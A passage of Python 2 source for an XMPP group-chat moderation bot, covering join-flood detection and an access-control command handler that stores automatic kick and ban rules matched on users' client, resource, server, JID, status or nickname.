     if not jid in FILTER_MEMBER[groupchat].keys():
      FILTER_MEMBER[groupchat][jid]={'lfly':0, 'lastprs':0,'new':0,'timz':0,'top':0} 
     if time.time()-FILTER_MEMBER[groupchat][jid]['lastprs']<=MAX_Time:                              
      FILTER_MEMBER[groupchat][jid]['lfly']+=1
      if FILTER_MEMBER[groupchat][jid]['lfly']>FILT_Join:
        if FILTER_MEMBER[groupchat][jid]['top']>=MAX_Join:
          FILTER_MEMBER[groupchat][jid]['top']=0
          FILTER_MEMBER[groupchat][jid]['lfly']=0                                                       
          ban1(cljid, groupchat, XFiltMSG[63]%(XFiltMSG[40]), jid)
        filter_melody1 (s, XFiltMSG[64], 'role', 'none')
        FILTER_MEMBER[groupchat][jid]['top']+=1		
     else: 
       FILTER_MEMBER[groupchat][jid]['lfly']=0
       FILTER_MEMBER[groupchat][jid]['top']=0
     FILTER_MEMBER[groupchat][jid]['lastprs']=time.time()
 except: pass

FILTER_chang = {}		
def melody_leave_nick(g, n, r, a, cljid):
 jid = get_true_jid(g+'/'+n)
 try: 
  if jid in FILTER_chang[g].keys() and a != "303": 
   del FILTER_chang[g][jid]
   return
 except: pass  
  
 if not g in GROUPCHATS:
  return
 if n == get_bot_nick(g):
  return  
 if not g in MUC_noisy:
  MUC_noisy[g]={} 
 if "on" in MUC_noisy[g].keys():
     msg(cljid,g,Xnoisy[3]%(n))        
register_leave_handler(melody_leave_nick)	

def filter_melody1(s, reason, moder,order):
    jid = get_true_jid(s)
    packet = IQ(CLIENTS[s[3]], 'set')
    query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
    i = query.addElement('item')
    i['nick'] = s[2]
    i[moder] = order
    i.addElement('reason').addContent(reason)
    reactor.callFromThread(packet.send, s[1])    
def filter_memberx(s,moderx):
    packet = IQ(CLIENTS[s[3]], 'set')
    query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
    i = query.addElement('item')
    i['nick'] = s[2]
    i['affiliation'] = moderx
    reactor.callFromThread(packet.send, s[1])
def filter_moderatorxx(s,moderx):
    packet = IQ(CLIENTS[s[3]], 'set')
    query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
    i = query.addElement('item')
    i['nick'] = s[2]  
    i['role'] = moderx   
    reactor.callFromThread(packet.send, s[1])        
register_presence_handler(hnd_filter_prs_melody)
######################################################
######################################################
##ACL
def add_acl(t, s, p):
 Wacc = access_level=str(user_level(s[1]+'/'+s[2], s[1]))
 acls = [Xacl[7],Xacl[8],Xacl[9],Xacl[10],Xacl[11],Xacl[12],Xacl[13],Xacl[14],Xacl[3],Xacl[1],Xacl[5],Xacl[15],Xacl[16],Xacl_1[0],
Xacl[17],Xacl[18],Xacl[19],Xacl[20],Xacl[21],Xacl[22],Xacl[23],Xacl[24],Xacl[25],Xacl[4],Xacl[6],Xacl[2]]          
 bndx = ["فصل".decode('utf8'),"طرد".decode('utf8'),"حجب".decode('utf8')]
 son = ["#"]
 if not s[1] in GROUPCHATS:
  return
 if not s[1] in BANOS:
  BANOS[s[1]]={} 
 if not s[1] in BANCAPS:
  BANCAPS[s[1]]={}
 if not s[1] in BANRES:
  BANRES[s[1]]={}
 if not s[1] in BANDO:
  BANDO[s[1]]={}
 if not s[1] in BANJID:
  BANJID[s[1]]={}
 if not s[1] in BANST:
  BANST[s[1]]={}
 if not s[1] in smart:
  smart[s[1]]={}
 if not s[1] in msgx:
  msgx[s[1]]={}
 if not s[1] in BADNICK:
  BADNICK[s[1]]={}
 if not s[1] in ROLEX:
  ROLEX[s[1]]={}
 if not s[1] in BADall:
  BADall[s[1]]={}   
 if not s[1] in BANOS_2:
  BANOS_2[s[1]]={}    
 if not p: reply(t, s, s[2]+' : '+Xacl[26])
					
 else:
  sp=p.split()

  if not sp[0] in acls: reply(t, s, s[2]+' : '+Xacl[26])
  else:
   if sp[0] ==Xacl[17]: 
    if Wacc == "100":     
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[2]  		
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0] 
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]		 
          if not xp in GBANOS and sp[0] == Xacl[17]:
           GBANOS[xp]={}
           GBANOS[xp][wp]={}
           GBANOS[xp][wp][tpx1]={}                                                                                 
           write_file(GBANOS_FILE, str(GBANOS))
           reply(t, s, s[2]+' : '+Xacl[27])
           for x in GROUPCHATS[s[1]].keys():
            banos_join_melody11(t, s, p,x)           
          else: 
           del GBANOS[xp]	
           write_file(GBANOS_FILE, str(GBANOS))		  
           GBANOS[xp]={}
           GBANOS[xp][wp]={}
           GBANOS[xp][wp][tpx1]={}                                                                                 
           write_file(GBANOS_FILE, str(GBANOS))
           reply(t, s, s[2]+' : '+Xacl[28])		 
         else: reply(t, s, s[2]+' : '+Xacl[34])   
        else: reply(t, s, s[2]+' : '+Xacl[31])
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                                  
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    else: reply(t, s, s[2]+' : '+XMSG12)		 
   if sp[0] == Xacl[18]:
    if Wacc == "100":   
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[2]                               
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]                                                                  
          if not xp in GBANRES:                                                                     
           GBANRES[xp]={}
           GBANRES[xp][wp]={}
           GBANRES[xp][wp][tpx1]={}                                                                                 
           write_file(GBANRES_FILE, str(GBANRES))
           reply(t, s, s[2]+' : '+Xacl[27])
          else: 
           del GBANRES[xp]
           write_file(GBANRES_FILE, str(GBANRES))		  
           GBANRES[xp]={}
           GBANRES[xp][wp]={}
           GBANRES[xp][wp][tpx1]={}                                                                                 
           write_file(GBANRES_FILE, str(GBANRES))
           reply(t, s, s[2]+' : '+Xacl[28])
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    else: reply(t, s, s[2]+' : '+XMSG12)	 
   if sp[0] == Xacl[20]:
    if Wacc == "100":   
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[2]                               
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]	                                                                  
          if not xp in GBANCAPS:                                                                     
           GBANCAPS[xp]={}
           GBANCAPS[xp][wp]={}
           GBANCAPS[xp][wp][tpx1]={}                                                                                 
           write_file(GBANCAPS_FILE, str(GBANCAPS))
           reply(t, s, s[2]+' : '+Xacl[27])
          else: 
           del GBANCAPS[xp]	 
           write_file(GBANCAPS_FILE, str(GBANCAPS))		 
           GBANCAPS[xp]={}
           GBANCAPS[xp][wp]={}
           GBANCAPS[xp][wp][tpx1]={}                                                                                 
           write_file(GBANCAPS_FILE, str(GBANCAPS))
           reply(t, s, s[2]+' : '+Xacl[28])
         else: reply(t, s, s[2]+' : '+Xacl[34])   
        else: reply(t, s, s[2]+' : '+Xacl[32])
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])
     except: reply(t, s, s[2]+' : '+XMSG5)
     return	
    else: reply(t, s, s[2]+' : '+XMSG12)	
   if sp[0] == Xacl[21]:
    if Wacc == "100":   
     try:
      if ":" in p:
       if " *" in p:
        if "@" not in sp[2]:	  
         xp = sp[2]                               
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p:
           wp=p.split("* ")[1].split(" #")[0]
           try:
            tpx1=p.split("# ",1)[1]
           except: tpx1=s[2]                                                                     
           if not xp in GBANJID:                                                                     
            GBANJID[xp]={}
            GBANJID[xp][wp]={}
            GBANJID[xp][wp][tpx1]={}                                                                                 
            write_file(GBANJID_FILEX, str(GBANJID))
            reply(t, s, s[2]+' : '+Xacl[27])
           else:
            del GBANJID[xp]	  
            write_file(GBANJID_FILEX, str(GBANJID))		   
            GBANJID[xp]={}
            GBANJID[xp][wp]={}
            GBANJID[xp][wp][tpx1]={}                                                                                 
            write_file(GBANJID_FILEX, str(GBANJID))
            reply(t, s, s[2]+' : '+Xacl[28])

          else: reply(t, s, s[2]+' : '+XMSG1)   
         else: reply(t, s, s[2]+' : '+XMSG2)
        else: reply(t, s, s[2]+' : '+Xacl[41])
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    else: reply(t, s, s[2]+' : '+XMSG12)	 
   if sp[0] == Xacl[22]:
    if Wacc == "100":   
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[2]                               
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]                                                                  
          if not xp in GBANST:                                                                     
           GBANST[xp]={}
           GBANST[xp][wp]={}
           GBANST[xp][wp][tpx1]={}                                                                                 
           write_file(GSTATUSBAD, str(GBANST))
           reply(t, s, s[2]+' : '+Xacl[27])
          else: 
           del GBANST[xp]
           write_file(GSTATUSBAD, str(GBANST))		  
           GBANST[xp]={}
           GBANST[xp][wp]={}
           GBANST[xp][wp][tpx1]={}                                                                                 
           write_file(GSTATUSBAD, str(GBANST))
           reply(t, s, s[2]+' : '+Xacl[28])

         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])
     except: reply(t, s, s[2]+' : '+XMSG5)
     return		
    else: reply(t, s, s[2]+' : '+XMSG12)	 
   if sp[0] == Xacl[24]:
    if Wacc == "100":      
     try:
      if ":" in p:
       if " *" in p:
        xp = p.split(": ")[1].split(" *")[0]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]                                                               
          if not xp in Gsmart:                                                                     
           Gsmart[xp]={}
           Gsmart[xp][wp]={}
           Gsmart[xp][wp][tpx1]={}                                                                                 
           write_file(Gsmart_FILE, str(Gsmart))
           reply(t, s, s[2]+' : '+Xacl[27])
          else:
           del Gsmart[xp]
           write_file(Gsmart_FILE, str(Gsmart))                                                              
           Gsmart[xp]={}
           Gsmart[xp][wp]={}
           Gsmart[xp][wp][tpx1]={}                                                                                 
           write_file(Gsmart_FILE, str(Gsmart))
           reply(t, s, s[2]+' : '+Xacl[28])
         else: reply(t, s, s[2]+' : '+Xacl[34])
        elif "قول".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          tpx1=p.split("# ",1)[1]                                                                  
          if not xp in Gmsgx:                                                                     
           Gmsgx[xp]={}
           Gmsgx[xp][wp]={}
           Gmsgx[xp][wp][tpx1]={}                                                                                 
           write_file(Gmsgx_FILE, str(Gmsgx))
           reply(t, s, s[2]+' : '+Xacl[27])
          else:
           del Gmsgx[xp]
           write_file(Gmsgx_FILE, str(Gmsgx))
           Gmsgx[xp]={}
           Gmsgx[xp][wp]={}
           Gmsgx[xp][wp][tpx1]={}                                                                                 
           write_file(Gmsgx_FILE, str(Gmsgx))
           reply(t, s, s[2]+' : '+Xacl[28])                                                                        
         else: reply(t, s, s[2]+' : '+Xacl[34])                                                             
        else: reply(t, s, s[2]+' : '+Xacl[33])
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29]) 
     except: reply(t, s, s[2]+' : '+XMSG5)
     return	
    else: reply(t, s, s[2]+' : '+XMSG12)		 
   if sp[0] == Xacl[23]:
    if Wacc == "100":   
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[2]                               
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]                                                                  
          if not xp in GBADNICK:                                                                     
           GBADNICK[xp]={}
           GBADNICK[xp][wp]={}
           GBADNICK[xp][wp][tpx1]={}                                                                                 
           write_file(GBADNICK_FILE, str(GBADNICK))
           reply(t, s, s[2]+' : '+Xacl[27])
          else: 
           del GBADNICK[xp]
           write_file(GBADNICK_FILE, str(GBADNICK))		  
           GBADNICK[xp]={}
           GBADNICK[xp][wp]={}
           GBADNICK[xp][wp][tpx1]={}                                                                                 
           write_file(GBADNICK_FILE, str(GBADNICK))
           reply(t, s, s[2]+' : '+Xacl[28])
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])
     except: reply(t, s, s[2]+' : '+XMSG5)
     return		
    else: reply(t, s, s[2]+' : '+XMSG12)
   if sp[0] == Xacl[25]:
    if Wacc == "100":   
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[2]                               
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]                                                                  
          if not xp in GBADall:                                                                     
           GBADall[xp]={}
           GBADall[xp][wp]={}
           GBADall[xp][wp][tpx1]={}                                                                                 
           write_file(GBADall_FILE, str(GBADall))
           reply(t, s, s[2]+' : '+Xacl[27])
          for x in GROUPCHATS[s[1]].keys():
           banos_join_melody11(t, s, p,x)			   
          else: 
           del GBADall[xp]
           write_file(GBADall_FILE, str(GBADall))		  
           GBADall[xp]={}
           GBADall[xp][wp]={}
           GBADall[xp][wp][tpx1]={}                                                                                 
           write_file(GBADall_FILE, str(GBADall))
           reply(t, s, s[2]+' : '+Xacl[28])
          for x in GROUPCHATS[s[1]].keys():
           banos_join_melody11(t, s, p,x)			   
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])
     except: reply(t, s, s[2]+' : '+XMSG5)
     return		
    else: reply(t, s, s[2]+' : '+XMSG12)    
   if sp[0] == Xacl[19]:
    if Wacc == "100":
     try:
      if ":" in p:
       if " *" in p:
        if "@" not in sp[2]:	  
         xp = sp[2]                               
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p:
           wp=p.split("* ")[1].split(" #")[0]
           try:
            tpx1=p.split("# ",1)[1]
           except: tpx1=s[2]                                                                    
           if not xp in GBANDO:                                                                     
            GBANDO[xp]={}
            GBANDO[xp][wp]={}
            GBANDO[xp][wp][tpx1]={}                                                                                 
            write_file(GBANDO_FILE, str(GBANDO))
            reply(t, s, s[2]+' : '+Xacl[27])
           else:
            del GBANDO[xp]	
            write_file(GBANDO_FILE, str(GBANDO))		  
            GBANDO[xp]={}
            GBANDO[xp][wp]={}
            GBANDO[xp][wp][tpx1]={}                                                                                 
            write_file(GBANDO_FILE, str(GBANDO))	
            reply(t, s, s[2]+' : '+Xacl[28])

          else: reply(t, s, s[2]+' : '+XMSG1)   
         else: reply(t, s, s[2]+' : '+XMSG2)
        else: reply(t, s, s[2]+' : '+Xacl[42])
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])  
     except: reply(t, s, s[2]+' : '+XMSG5)
     return	
    else: reply(t, s, s[2]+' : '+XMSG12)		 
   if sp[0] ==Xacl[15]:                
    try:
     if ":" in p:
      if "member" in p.split(":",1)[1].split("-")[0] or "moderator" in p.split(":",1)[1].split("-")[0] or "none" in p.split(":",1)[1].split("-")[0] or "visitor" in p.split(":",1)[1].split("-")[0]:                  
       if " *" in p:
        xp = sp[2]
        if "فصل".decode('utf8') in p.split("*",1)[1] or "طرد".decode('utf8') in p.split("*",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]	                                                             
          if not xp in ROLEX[s[1]].keys():
           ROLEX[s[1]][xp]={}
           ROLEX[s[1]][xp][wp]={}
           ROLEX[s[1]][xp][wp][tpx1]={}                                                                                 
           write_file(ROLEX_FILE, str(ROLEX))
           reply(t, s, s[2]+' : '+Xacl[27])
          else:
           del ROLEX[s[1]][xp]	
           write_file(ROLEX_FILE, str(ROLEX))                  
           ROLEX[s[1]][xp]={}
           ROLEX[s[1]][xp][wp]={}
           ROLEX[s[1]][xp][wp][tpx1]={}                                                                                 
           write_file(ROLEX_FILE, str(ROLEX))
           reply(t, s, s[2]+' : '+Xacl[28])                  
         else: reply(t, s, s[2]+' : '+Xacl[39]%(sp[0]+" "+sp[1]+" "+sp[2]+" "+sp[3]+" "+sp[4]))  
        elif "none" in p.split("*",1)[1].split("$")[0] or "visitor" in p.split("*",1)[1].split("$")[0] or "member" in p.split("*",1)[1].split("$")[0]:
         if "|" in p:
          wp=p.split("* ")[1].split(" |")[0]
          try:
           tpx1=p.split("| ",1)[1]
          except: tpx1="0"
          if not xp in ROLEX[s[1]].keys():
           ROLEX[s[1]][xp]={}
           ROLEX[s[1]][xp][wp]={}
           ROLEX[s[1]][xp][wp][tpx1]={}                                                                                 
           write_file(ROLEX_FILE, str(ROLEX))
           reply(t, s, s[2]+' : '+Xacl[27])
          else:
           del ROLEX[s[1]][xp]	
           write_file(ROLEX_FILE, str(ROLEX))                  
           ROLEX[s[1]][xp]={}
           ROLEX[s[1]][xp][wp]={}
           ROLEX[s[1]][xp][wp][tpx1]={}                                                                                 
           write_file(ROLEX_FILE, str(ROLEX))
           reply(t, s, s[2]+' : '+Xacl[28])                  
         else: reply(t, s, s[2]+' : '+Xacl[40]%(sp[0]+" "+sp[1]+" "+sp[2]+" "+sp[3]+" "+sp[4]))                                                                 
        else: reply(t, s, s[2]+' : '+Xacl[38]%(sp[2],sp[2],sp[2],sp[2],sp[2])) 
       else: reply(t, s, s[2]+' : '+Xacl[37])  
      else: reply(t, s, s[2]+' : '+Xacl[36])                                              
                                                                              
     else: reply(t, s, s[2]+' : '+Xacl[35])                                                 
    except: reply(t, s, s[2]+' : '+XMSG5)               
    return                
   if sp[0] ==Xacl[8]:                
    try:
     if ":" in p:
      if " *" in p:
       xp = sp[2]    	   
       if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0] 
         try:
          tpx1=p.split("# ",1)[1]
         except: tpx1=s[2]		 
         if not xp in BANOS[s[1]].keys():
          BANOS[s[1]][xp]={}
          BANOS[s[1]][xp][wp]={}
          BANOS[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BANOS_FILE, str(BANOS))
          reply(t, s, s[2]+' : '+Xacl[27])
          for x in GROUPCHATS[s[1]].keys():
           banos_join_melody11(t, s, p,x)	
         else: 
          del BANOS[s[1]][xp]	
          write_file(BANOS_FILE, str(BANOS))		  
          BANOS[s[1]][xp]={}
          BANOS[s[1]][xp][wp]={}
          BANOS[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BANOS_FILE, str(BANOS))
          reply(t, s, s[2]+' : '+Xacl[28])		 
        else: reply(t, s, s[2]+' : '+Xacl[34])   
       else: reply(t, s, s[2]+' : '+Xacl[31])
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29]) 
                                        
    except: reply(t, s, s[2]+' : '+XMSG5)
    return
	
   if sp[0] == Xacl_1[0]:
    try:
     if ":" in p:
      if " *" in p:
       xp = sp[2]                               
       if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0]
         try:
          tpx1=p.split("# ",1)[1]
         except: tpx1=s[2]                                                                  
         if not xp in BANOS_2[s[1]].keys():                                                                     
          BANOS_2[s[1]][xp]={}
          BANOS_2[s[1]][xp][wp]={}
          BANOS_2[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BANOS_2_FILE, str(BANOS_2))
          reply(t, s, s[2]+' : '+Xacl[27])
         else: 
          del BANOS_2[s[1]][xp]
          write_file(BANOS_2_FILE, str(BANOS_2))		  
          BANOS_2[s[1]][xp]={}
          BANOS_2[s[1]][xp][wp]={}
          BANOS_2[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BANOS_2_FILE, str(BANOS_2))
          reply(t, s, s[2]+' : '+Xacl[28])

        else: reply(t, s, s[2]+' : '+XMSG1)   
       else: reply(t, s, s[2]+' : '+XMSG2)
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29])
    except: reply(t, s, s[2]+' : '+XMSG5)
    return	
		
	
   if sp[0] == Xacl[9]:
    try:
     if ":" in p:
      if " *" in p:
       xp = sp[2]                               
       if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0]
         try:
          tpx1=p.split("# ",1)[1]
         except: tpx1=s[2]	                                                                  
         if not xp in BANCAPS[s[1]].keys():                                                                     
          BANCAPS[s[1]][xp]={}
          BANCAPS[s[1]][xp][wp]={}
          BANCAPS[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BANCAPS_FILE, str(BANCAPS))
          reply(t, s, s[2]+' : '+Xacl[27])
         else: 
          del BANCAPS[s[1]][xp]	 
          write_file(BANCAPS_FILE, str(BANCAPS))		 
          BANCAPS[s[1]][xp]={}
          BANCAPS[s[1]][xp][wp]={}
          BANCAPS[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BANCAPS_FILE, str(BANCAPS))
          reply(t, s, s[2]+' : '+Xacl[28])
        else: reply(t, s, s[2]+' : '+Xacl[34])   
       else: reply(t, s, s[2]+' : '+Xacl[32])
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29])
    except: reply(t, s, s[2]+' : '+XMSG5)
    return
   if sp[0] == Xacl[7]:
    try:
     if ":" in p:
      if " *" in p:
       xp = sp[2]                               
       if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0]
         try:
          tpx1=p.split("# ",1)[1]
         except: tpx1=s[2]                                                                  
         if not xp in BANRES[s[1]].keys():                                                                     
          BANRES[s[1]][xp]={}
          BANRES[s[1]][xp][wp]={}
          BANRES[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BANRES_FILE, str(BANRES))
          reply(t, s, s[2]+' : '+Xacl[27])
         else: 
          del BANRES[s[1]][xp]
          write_file(BANRES_FILE, str(BANRES))		  
          BANRES[s[1]][xp]={}
          BANRES[s[1]][xp][wp]={}
          BANRES[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BANRES_FILE, str(BANRES))
          reply(t, s, s[2]+' : '+Xacl[28])

        else: reply(t, s, s[2]+' : '+XMSG1)   
       else: reply(t, s, s[2]+' : '+XMSG2)
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29])
    except: reply(t, s, s[2]+' : '+XMSG5)
    return
   if sp[0] == Xacl[16]:
    try:
     if ":" in p:
      if " *" in p:
       xp = sp[2]                               
       if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0]
         try:
          tpx1=p.split("# ",1)[1]
         except: tpx1=s[2]                                                                  
         if not xp in BADall[s[1]].keys():                                                                     
          BADall[s[1]][xp]={}
          BADall[s[1]][xp][wp]={}
          BADall[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BADall_FILE, str(BADall))
          reply(t, s, s[2]+' : '+Xacl[27])
          for x in GROUPCHATS[s[1]].keys():
           banos_join_melody11(t, s, p,x)		  
         else: 
          del BADall[s[1]][xp]
          write_file(BADall_FILE, str(BADall))		  
          BADall[s[1]][xp]={}
          BADall[s[1]][xp][wp]={}
          BADall[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BADall_FILE, str(BADall))
          reply(t, s, s[2]+' : '+Xacl[28])
          for x in GROUPCHATS[s[1]].keys():
           banos_join_melody11(t, s, p,x)			  

        else: reply(t, s, s[2]+' : '+XMSG1)   
       else: reply(t, s, s[2]+' : '+XMSG2)
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29])
    except: reply(t, s, s[2]+' : '+XMSG5)
    return
   if sp[0] == Xacl[10]:
    try:
     if ":" in p:
      if " *" in p:
       if "@" not in sp[2]:	  
        xp = sp[2]                               
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]                                                                    
          if not xp in BANDO[s[1]].keys():                                                                     
           BANDO[s[1]][xp]={}
           BANDO[s[1]][xp][wp]={}
           BANDO[s[1]][xp][wp][tpx1]={}                                                                                 
           write_file(BANDO_FILE, str(BANDO))
           reply(t, s, s[2]+' : '+Xacl[27])
          else:
           del BANDO[s[1]][xp]	
           write_file(BANDO_FILE, str(BANDO))		  
           BANDO[s[1]][xp]={}
           BANDO[s[1]][xp][wp]={}
           BANDO[s[1]][xp][wp][tpx1]={}                                                                                 
           write_file(BANDO_FILE, str(BANDO))		 
           reply(t, s, s[2]+' : '+Xacl[28])

         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[42])
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29])
    except: reply(t, s, s[2]+' : '+XMSG5)
    return
   if sp[0] == Xacl[11]:
    try:
     if ":" in p:
      if " *" in p:
       if "@" not in sp[2]:	  
        xp = sp[2]                               
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0]
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]                                                                     
          if not xp in BANJID[s[1]].keys():                                                                     
           BANJID[s[1]][xp]={}
           BANJID[s[1]][xp][wp]={}
           BANJID[s[1]][xp][wp][tpx1]={}                                                                                 
           write_file(BANJID_FILEX, str(BANJID))
           reply(t, s, s[2]+' : '+Xacl[27])
          else:
           del BANJID[s[1]][xp]	  
           write_file(BANJID_FILEX, str(BANJID))		   
           BANJID[s[1]][xp]={}
           BANJID[s[1]][xp][wp]={}
           BANJID[s[1]][xp][wp][tpx1]={}                                                                                 
           write_file(BANJID_FILEX, str(BANJID))
           reply(t, s, s[2]+' : '+Xacl[28])

         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[41])
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29])
    except: reply(t, s, s[2]+' : '+XMSG5)
    return
   if sp[0] == Xacl[12]:
    try:
     if ":" in p:
      if " *" in p:
       xp = sp[2]                               
       if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0]
         try:
          tpx1=p.split("# ",1)[1]
         except: tpx1=s[2]                                                                  
         if not xp in BANST[s[1]].keys():                                                                     
          BANST[s[1]][xp]={}
          BANST[s[1]][xp][wp]={}
          BANST[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(STATUSBAD, str(BANST))
          reply(t, s, s[2]+' : '+Xacl[27])
         else: 
          del BANST[s[1]][xp]
          write_file(STATUSBAD, str(BANST))		  
          BANST[s[1]][xp]={}
